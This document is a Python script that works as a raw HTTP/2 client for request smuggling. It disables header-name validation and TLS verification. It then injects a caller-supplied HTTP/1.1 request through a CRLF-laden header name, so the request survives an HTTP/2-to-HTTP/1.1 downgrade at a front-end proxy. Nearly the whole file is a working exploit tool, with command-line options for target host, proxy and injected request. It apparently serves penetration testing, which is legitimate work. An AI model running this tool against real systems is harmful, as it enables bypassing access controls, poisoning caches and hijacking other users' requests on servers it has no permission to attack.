#!/usr/bin/env python3
"""Raw HTTP/2 client for request-smuggling work.

Sends HTTP/2 with header-name validation disabled so caller-supplied CRLF
survives into the downgrade to HTTP/1.1.
"""
from __future__ import annotations

import argparse
import socket
import ssl
import sys

from h2.config import H2Configuration
from h2.connection import H2Connection
from h2.events import (DataReceived, ResponseReceived, StreamEnded,
                       TrailersReceived)


def open_tunnel(proxy: str | None, host: str, port: int) -> socket.socket:
    if not proxy:
        return socket.create_connection((host, port), timeout=15)
    ph, _, pp = proxy.replace("http://", "").partition(":")
    s = socket.create_connection((ph, int(pp or 8080)), timeout=15)
    req = f"CONNECT {host}:{port} HTTP/1.1\r\nHost: {host}:{port}\r\n\r\n"
    s.sendall(req.encode())
    buf = b""
    while b"\r\n\r\n" not in buf:
        chunk = s.recv(4096)
        if not chunk:
            raise RuntimeError("proxy closed during CONNECT")
        buf += chunk
    status = buf.split(b"\r\n", 1)[0]
    if b" 200 " not in status and not status.endswith(b" 200"):
        raise RuntimeError(f"CONNECT failed: {status!r}")
    return s


def run(host: str, port: int, proxy: str | None, raw_name: bytes,
        authority: str, dry: bool) -> int:
    sock = open_tunnel(proxy, host, port)
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.set_alpn_protocols(["h2"])
    tls = ctx.wrap_socket(sock, server_hostname=host)
    if tls.selected_alpn_protocol() != "h2":
        print(f"[!] ALPN negotiated {tls.selected_alpn_protocol()!r}, not h2", file=sys.stderr)
        return 2

    cfg = H2Configuration(client_side=True, header_encoding=None)
    conn = H2Connection(config=cfg)
    conn.local_settings.enable_push = 0
    conn.initiate_connection()
    tls.sendall(conn.data_to_send())

    headers = [
        (b":method", b"POST"),
        (b":path", b"/"),
        (b":scheme", b"https"),
        (b":authority", authority.encode()),
        (b"content-length", b"0"),
        (raw_name, b"x"),
    ]
    if dry:
        print("header name bytes:")
        print(repr(raw_name))
        print("decoded:")
        print(raw_name.decode("latin-1"))
        return 0

    conn.send_headers(1, headers, end_stream=True)
    tls.sendall(conn.data_to_send())

    body = bytearray()
    status = None
    tls.settimeout(15)
    while True:
        try:
            data = tls.recv(65535)
        except socket.timeout:
            break
        if not data:
            break
        for ev in conn.receive_data(data):
            if isinstance(ev, ResponseReceived):
                status = dict(ev.headers).get(b":status", b"?").decode()
            elif isinstance(ev, DataReceived):
                body += ev.data
                conn.acknowledge_received_data(ev.flow_controlled_length, ev.stream_id)
            elif isinstance(ev, StreamEnded):
                pass
        out = conn.data_to_send()
        if out:
            tls.sendall(out)
        if status and not body:
            continue
        if status:
            break

    print(f"[+] status: {status}")
    print(f"[+] body bytes: {len(body)}")
    print(body.decode("utf-8", "replace")[:4000])
    return 0


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True)
    ap.add_argument("--port", type=int, default=443)
    ap.add_argument("--proxy", default=None)
    ap.add_argument("--authority", default=None)
    ap.add_argument("--inject", default="", help="HTTP/1.1 request text smuggled via header name")
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()

    authority = args.authority or args.host
    inject = args.inject.replace("\\r", "\r").replace("\\n", "\n").encode()
    raw_name = b"foo: bar\r\n\r\n" + inject + b"\r\n\r\nx"
    return run(args.host, args.port, args.proxy, raw_name, authority, args.dry_run)


if __name__ == "__main__":
    sys.exit(main())
